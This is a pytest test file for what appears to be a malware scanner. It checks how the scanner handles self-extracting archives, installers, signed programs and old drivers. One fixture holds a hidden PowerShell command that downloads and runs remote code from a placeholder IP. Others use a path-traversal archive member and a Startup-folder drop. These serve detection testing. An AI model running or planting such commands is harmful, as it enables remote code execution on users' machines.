"""Programs with something appended: self-extracting archives, installers, old drivers."""
import io
import os
from pathlib import Path

import pytest

from zscan import signature
from zscan.scanner import Scanner
from zscan.signature import Signature
from zscan.yara_engine import YaraEngine

from samples import CODE_RX, DATA_RW, EICAR, build_nsis, build_pe, build_rar5, make_zip, packed_like_pe


@pytest.fixture(scope="module")
def engine():
    return YaraEngine(community=False)


def program(overlay=b"", certificate=None, **kw):
    return build_pe([(b".text", b"\x90" * 300 + b"\xc3", CODE_RX), (b".data", b"settings\x00" * 10, DATA_RW)],
                    overlay=overlay, certificate=certificate, **kw)


def scan(engine, tmp_path, data, name="setup.exe"):
    p = tmp_path / name
    p.write_bytes(data)
    return Scanner(engine).scan_file(p)


def members(rep):
    return [c.path.split("!", 1)[1] for c in rep.children]


def titles(rep):
    return [f.title for f in rep.findings]


def make_7z(files):
    py7zr = pytest.importorskip("py7zr")
    buf = io.BytesIO()
    with py7zr.SevenZipFile(buf, "w") as z:
        for name, data in files.items():
            z.writestr(data, name)
    return buf.getvalue()


# ------------------------------------------------------------------ self-extracting archives

def test_self_extracting_7z(engine, tmp_path):
    pytest.importorskip("zscan.libarchive").available("7z") or pytest.skip("libarchive not found")
    config = ';!@Install@!UTF-8!\r\nTitle="Tools"\r\n;!@InstallEnd@!\r\n'.encode()   # as 7-Zip's SFX modules have it
    rep = scan(engine, tmp_path, program(config + make_7z({"readme.txt": b"hi", "bin/eicar.com": EICAR})))
    assert members(rep) == ["readme.txt", "bin/eicar.com"] and rep.verdict == "malicious"
    assert "Self-extracting 7-Zip archive" in titles(rep)


def test_self_extracting_rar(engine, tmp_path):
    pytest.importorskip("zscan.libarchive").available("rar") or pytest.skip("libarchive not found")
    rep = scan(engine, tmp_path, program(build_rar5({"eicar.com": EICAR})))
    assert members(rep) == ["eicar.com"] and rep.verdict == "malicious"
    assert "Self-extracting RAR archive" in titles(rep)


def test_self_extracting_zip(engine, tmp_path):
    rep = scan(engine, tmp_path, program(make_zip({"docs/a.txt": b"hello", "eicar.com": EICAR})))
    assert members(rep) == ["docs/a.txt", "eicar.com"] and rep.verdict == "malicious"
    assert ("Contains malicious file", "eicar.com") in [(f.title, f.detail) for f in rep.findings]


def test_member_names_of_self_extracting_archives_are_checked(engine, tmp_path):
    rep = scan(engine, tmp_path, program(make_zip({"../../Startup/run.cmd": b"echo hi"})))
    assert "Member name climbs out of the folder it unpacks to" in titles(rep)


def test_text_in_the_archive_is_not_counted_twice(engine, tmp_path):
    # Stored members are plain text inside the program too; only the member counts them.
    import zipfile
    script = b"powershell -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a')"
    rep = scan(engine, tmp_path, program(make_zip({"run.cmd": script}, compression=zipfile.ZIP_STORED)))
    assert [f.source for f in rep.findings if f.source == "strings"] == []
    assert rep.children[0].verdict != "clean"


# ------------------------------------------------------------------ installers ZScan can't unpack

@pytest.mark.parametrize("overlay, note", [
    (b"\0\0\0\0\xef\xbe\xad\xdeNullsoftInst" + bytes(range(256)) * 64, "NSIS installer: the first header"),
    (b"Inno Setup Setup Data (6.2.2)" + bytes(32) + bytes(range(256)) * 64, "Inno Setup installer: the"),
    (os.urandom(3 << 20), "of compressed or encrypted data after the program"),
])
def test_installers_that_are_not_unpacked_are_said_to_be_unscanned(engine, tmp_path, overlay, note):
    rep = scan(engine, tmp_path, program(overlay))
    assert rep.children == [] and rep.partly_scanned
    assert any(note in u for u in rep.unscanned), rep.unscanned


@pytest.mark.parametrize("overlay", [
    b"A" * 5000,                                                  # plain data
    os.urandom(200_000),                                          # dense, but small
    os.urandom(100_000) + b"PK\x03\x04" + os.urandom(100_000),    # a zip header by chance
])
def test_other_appended_data_is_left_alone(engine, tmp_path, overlay):
    rep = scan(engine, tmp_path, program(overlay))
    assert rep.children == [] and rep.unscanned == []


# ------------------------------------------------------------------ signed self-extracting archives

@pytest.fixture
def signed_as(monkeypatch):
    def fake(sig):
        monkeypatch.setattr(signature, "check", lambda path: sig)
    return fake


VALID = Signature(signature.VALID, signature.EMBEDDED, "Contoso Ltd")


def test_members_count_as_part_of_a_signed_program(engine, tmp_path, signed_as):
    signed_as(VALID)
    inside = make_zip({"tool.exe": packed_like_pe()})
    rep = scan(engine, tmp_path, program(inside, certificate=b"\x30\x82fake-pkcs7"))
    assert rep.children[0].verdict_if_all_counted == "suspicious"
    assert rep.verdict == "clean" and rep.children[0].verdict == "clean"
    assert "Validly signed by Contoso Ltd" in titles(rep)


def test_malware_in_a_signed_program_still_counts(engine, tmp_path, signed_as):
    signed_as(VALID)
    rep = scan(engine, tmp_path, program(make_zip({"eicar.com": EICAR}), certificate=b"\x30\x82fake-pkcs7"))
    assert rep.verdict == "malicious"


def test_an_archive_added_after_signing_is_not_covered(engine, tmp_path, signed_as):
    signed_as(VALID)
    data = program(certificate=b"\x30\x82fake-pkcs7") + make_zip({"tool.exe": packed_like_pe()})
    rep = scan(engine, tmp_path, data)
    assert members(rep) == ["tool.exe"]
    assert rep.children[0].verdict == "suspicious" and rep.verdict == "suspicious"


# ------------------------------------------------------------------ old drivers

def driver(subsystem):
    return build_pe([(b".text", b"\x90" * 300 + b"\xc3", CODE_RX),
                     (b"INIT", b"\x90" * 200 + b"\xc3", 0xE2000020)],   # code, discardable, RWX
                    subsystem=subsystem)


def test_the_writable_start_up_section_of_old_drivers_does_not_count(engine, tmp_path):
    rep = scan(engine, tmp_path, driver(subsystem=1), name="olddrv.sys")
    assert [(f.severity, f.title) for f in rep.findings if "writable" in f.title] == \
        [(1, "Driver's start-up section is writable and executable")]
    assert rep.verdict == "clean"


def test_the_same_section_in_a_program_still_counts(engine, tmp_path):
    rep = scan(engine, tmp_path, driver(subsystem=2), name="app.exe")
    assert "Section 'INIT' is writable and executable" in titles(rep) and rep.verdict == "suspicious"


# ------------------------------------------------------------------ NSIS installers

NSIS_FILES = {"$INSTDIR": {"readme.txt": b"hello", "eicar.com": EICAR}, "$INSTDIR\\bin": {"tool.cmd": b"@echo hi"}}


@pytest.mark.parametrize("method", ["zlib", "lzma"])
@pytest.mark.parametrize("solid", [False, True])
@pytest.mark.parametrize("wide", [False, True])
def test_nsis_installer_files_are_scanned(engine, tmp_path, method, solid, wide):
    inst = build_nsis(NSIS_FILES, method=method, solid=solid, wide=wide, extra_blocks=[b"icon bytes"])
    rep = scan(engine, tmp_path, program(inst))
    assert members(rep)[:3] == ["$INSTDIR\\readme.txt", "$INSTDIR\\eicar.com", "$INSTDIR\\bin\\tool.cmd"]
    assert members(rep)[3].startswith("[installer data at ")
    assert rep.verdict == "malicious" and "NSIS installer" in titles(rep)
    assert not rep.unscanned


def test_nsis_file_into_the_startup_folder(engine, tmp_path):
    from zscan import nsis
    assert nsis._special(nsis.SHELL, 0, 0x07, 0x80) == "$SMSTARTUP"
    # The output folder is $SMSTARTUP: shell-folder code 2, then CSIDL 7, as makensis writes it.
    inst = build_nsis({"\x02\x07\x80": {"run.vbs": b"MsgBox 1"}})
    rep = scan(engine, tmp_path, program(inst))
    assert members(rep) == ["$SMSTARTUP\\run.vbs"]
    assert "Installer puts files in the Startup folder" in titles(rep)


def test_damaged_nsis_data_is_noted(engine, tmp_path):
    inst = build_nsis(NSIS_FILES)
    rep = scan(engine, tmp_path, program(inst[:60] + b"\xff" * 200))
    assert rep.partly_scanned and any("NSIS installer" in u for u in rep.unscanned), rep.unscanned


def test_nsis_size_limits_hold(engine, tmp_path):
    from zscan import nsis
    from zscan.archives import Budget, Limits
    data = program(build_nsis({"$INSTDIR": {"big.bin": b"\0" * 100000}}, method="lzma", solid=True))
    out = list(nsis.members(data, nsis.find(data), Budget(Limits(max_member_bytes=50000))))
    assert out[0].data is None and "larger than" in out[0].note
